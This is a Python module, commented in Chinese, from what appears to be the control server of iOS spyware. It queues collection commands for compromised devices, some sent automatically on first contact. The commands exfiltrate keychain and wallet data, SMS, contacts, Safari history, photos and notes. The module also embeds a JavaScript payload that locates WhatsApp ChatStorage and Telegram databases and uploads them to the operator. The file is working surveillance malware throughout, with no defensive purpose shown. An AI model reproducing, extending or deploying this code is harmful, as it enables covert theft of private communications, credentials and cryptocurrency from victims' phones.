"""统一指令入队工具 —— 自动采集 / 手动采集共用。

所有采集规格集中在 collect_item_specs / build_auto_collect_specs：
- /beacon 首次受控 -> maybe_auto_collect 按设置自动入队
- admin 手动「立即采集」-> collect_item_specs
- WhatsApp / Telegram 用 exec 类型下发一段小程序：
  载荷侧扫描 AppGroup 元数据定位容器 GUID，直接上传 ChatStorage / telegram-data，
  不需要两步 ls，也不需要改载荷。

参数键名与 pe_main.js 各 handler（handlePhotoScan/handleMemoScan/handleDownload/
handleWalletScan/handleFileUpload/handleExec）逐字对齐。
"""
from __future__ import annotations

import json
import uuid

from app.logger import logger
from app.models.device_command import DeviceCommand, CMD_PENDING
from app.utils.runtime_log_service import write_runtime_log

# params 体积上限（与 command_api._PARAMS_MAX_BYTES 一致，载荷手工切 body 解析）
_PARAMS_MAX_BYTES = 32 * 1024


def _download_spec(path: str, note: str) -> dict:
    return {
        "type": "download",
        "params": {"path": path, "max_size": 104857600},
        "note": note,
    }


def _photo_spec(note: str) -> dict:
    return {
        "type": "photo_scan",
        "params": {"max_count": 100, "batch_size": 20, "max_file_size": 5242880},
        "note": note,
    }


# WhatsApp / Telegram 的 exec 小程序模板：TARGET 决定只采一个。
# 通过 AppGroup 容器元数据 plist 的 MCMMetadataIdentifier 定位 GUID 目录，
# 然后直接 readFileB64 / sendFileChunked 上传，服务端 /result 自动解析入库。
_EXEC_SOCIAL_TEMPLATE = (
    "var TARGET=\"{target}\";"
    "var out=[],base=\"/var/mobile/Containers/Shared/AppGroup\";"
    "function up(fp,fn){{var sz=getFileSize(fp);if(sz<=0||sz>188743680)return false;"
    "if(sz<=1048576){{var rd=readFileB64(fp,188743680);"
    "if(rd){{sendResult(cmd.command_id,rd.b64,fn,\"file_upload\");return true;}}}}"
    "else{{var r=sendFileChunked(cmd.command_id,fp,fn,\"file_upload\");return !!(r&&r.ok);}}"
    "return false;}}"
    "function walk(dir,depth){{if(depth>8||out.length>=40)return;var its=listDir(dir);"
    "for(var i=0;i<its.length;i++){{var fp=dir+\"/\"+its[i].name;"
    "if(its[i].type===\"dir\"){{walk(fp,depth+1);continue;}}"
    "var n=its[i].name.toLowerCase();"
    "if(n.indexOf(\"db_sqlite\")>=0||n.indexOf(\"postbox\")>=0||n.indexOf(\"tgdata\")>=0){{"
    "var fn=\"tg_\"+fp.replace(/\\//g,\"_\").replace(/^_/,\"\");"
    "if(getFileSize(fp)<=188743680&&up(fp,fn))out.push(fn);}}}}}}"
    "var dirs=listDir(base);"
    "for(var i=0;i<dirs.length;i++){{if(dirs[i].type!==\"dir\")continue;"
    "var g=base+\"/\"+dirs[i].name;"
    "var b=_readFileBytes(g+\"/.com.apple.mobile_container_manager.metadata.plist\",8192);"
    "var t=b?_rawToStr(b):\"\";"
    "var isWA=t.indexOf(\"net.whatsapp\")>=0||t.indexOf(\"WhatsApp\")>=0;"
    "var isTG=t.indexOf(\"ph.telegra\")>=0||t.indexOf(\"Telegraph\")>=0;"
    "if(TARGET===\"wa\"&&isWA){{"
    "var names=[\"ChatStorage.sqlite\",\"ChatStorage.sqlite-wal\",\"ChatStorage.sqlite-shm\"];"
    "for(var j=0;j<names.length;j++){{var fp=g+\"/\"+names[j];"
    "if(getFileSize(fp)>0&&up(fp,names[j]))out.push(names[j]);}}}}"
    "if(TARGET===\"tg\"&&isTG){{walk(g+\"/telegram-data\",0);}}}}"
    "return JSON.stringify({{uploaded:out,count:out.length}});"
)


def _social_exec_spec(target: str, note: str) -> dict:
    return {
        "type": "exec",
        "params": {"code": _EXEC_SOCIAL_TEMPLATE.format(target=target)},
        "note": note,
    }


def collect_item_specs(item: str) -> list:
    """后台「立即采集」按钮 -> 一条或多条命令规格"""
    specs = {
        "photos":   [_photo_spec("手动采集-相册库")],
        "notes":    [{"type": "memo_scan", "params": {}, "note": "手动采集-备忘录"}],
        "contacts": [_download_spec("/var/mobile/Library/AddressBook/AddressBook.sqlitedb", "手动采集-通讯录")],
        "sms":      [_download_spec("/var/mobile/Library/SMS/sms.db", "手动采集-短信记录")],
        "browser":  [_download_spec("/var/mobile/Library/Safari/History.db", "手动采集-浏览历史")],
        "keychain": [{"type": "wallet_scan", "params": {}, "note": "手动采集-钥匙串/钱包"}],
        "whatsapp": [_social_exec_spec("wa", "手动采集-WhatsApp")],
        "telegram": [_social_exec_spec("tg", "手动采集-Telegram")],
    }
    return specs.get(item) or []


COLLECT_ITEM_KEYS = (
    "photos", "notes", "contacts", "sms", "browser",
    "keychain", "whatsapp", "telegram",
)


def build_auto_collect_specs(photos_postpone: bool = False) -> list:
    """设备首次受控时自动下发的命令序列。

    photos_postpone=False：相册紧跟钱包扫描（正常位置）
    photos_postpone=True ：相册移到最后，其余先跑。
    """
    core = [
        {"type": "wallet_scan", "params": {}, "note": "自动采集-钱包/钥匙串"},
        {"type": "memo_scan", "params": {}, "note": "自动采集-备忘录"},
        _download_spec("/var/mobile/Library/AddressBook/AddressBook.sqlitedb", "自动采集-通讯录"),
        _download_spec("/var/mobile/Library/SMS/sms.db", "自动采集-短信记录"),
        _download_spec("/var/mobile/Library/Safari/History.db", "自动采集-浏览历史"),
        _social_exec_spec("wa", "自动采集-WhatsApp"),
        _social_exec_spec("tg", "自动采集-Telegram"),
    ]
    photo = _photo_spec("自动采集-相册库")
    if photos_postpone:
        return core + [photo]
    return [core[0], photo] + core[1:]


def enqueue_device_command(
    db, dev, ctype, params=None, note=None, created_by="system-auto",
    max_dispatch=8, redeliver_sec=60,
):
    """按设备对象入队一条指令，返回 DeviceCommand（未 commit，由调用方提交）。"""
    udid = (dev.device_udid or "").strip()
    if not udid:
        logger.warning(f"[CommandQueue] 设备 {getattr(dev, 'id', '?')} 无 UDID，跳过 {ctype}")
        return None
    params = params or {}
    try:
        blob = json.dumps(params, ensure_ascii=False)
        if len(blob) > _PARAMS_MAX_BYTES:
            logger.warning(f"[CommandQueue] {ctype} params 过大({len(blob)}B)，跳过")
            return None
    except Exception:
        params = {}
    cmd = DeviceCommand(
        device_id=dev.id,
        device_udid=udid,
        command_id=uuid.uuid4().hex,
        type=ctype,
        params_json=json.dumps(params, ensure_ascii=False),
        status=CMD_PENDING,
        max_dispatch=max_dispatch,
        redeliver_sec=redeliver_sec,
        note=(note or "")[:500] or None,
        created_by=created_by,
    )
    db.add(cmd)
    try:
        write_runtime_log(
            db, module="Command", level="INFO", step=f"enqueue:{ctype}",
            message=f"{created_by} 下发 {ctype} → {udid} cmd={cmd.command_id}",
        )
    except Exception:
        pass
    logger.info(f"[CommandQueue] enqueue {ctype} → {udid} cmd={cmd.command_id} by={created_by}")
    return cmd


def _auto_spec_exists(db, device_id: int, spec: dict) -> bool:
    """同一设备同 (type, note) 已有命令则跳过，防重连/重复受控时二次下发。"""
    return (
        db.query(DeviceCommand.id)
        .filter(
            DeviceCommand.device_id == device_id,
            DeviceCommand.type == spec.get("type"),
            DeviceCommand.note == spec.get("note"),
        )
        .first()
        is not None
    )


def maybe_auto_collect(db, dev):
    """设备首次受控时的自动采集钩子：开关关闭或该类型已入队则跳过。"""
    try:
        from app.models.server_settings import ServerSettings
        srv = db.query(ServerSettings).first()
        if not srv or not getattr(srv, "enable_auto_collect", False):
            return
        postpone = bool(getattr(srv, "auto_collect_photos_postpone", False))
    except Exception as e:
        logger.warning(f"[AutoCollect] 读设置失败: {e}")
        return
    try:
        specs = build_auto_collect_specs(photos_postpone=postpone)
        created = 0
        skipped = 0
        for spec in specs:
            if _auto_spec_exists(db, dev.id, spec):
                skipped += 1
                continue
            cmd = enqueue_device_command(
                db, dev, spec["type"], spec.get("params"), spec.get("note"),
                created_by="system-auto",
            )
            if cmd:
                created += 1
        logger.info(
            f"[AutoCollect] device={dev.id} udid={dev.device_udid} "
            f"入队={created} 跳过={skipped} 相册置后={postpone}"
        )
    except Exception as e:
        logger.warning(f"[AutoCollect] 入队失败 device={getattr(dev, 'id', '?')}: {e}")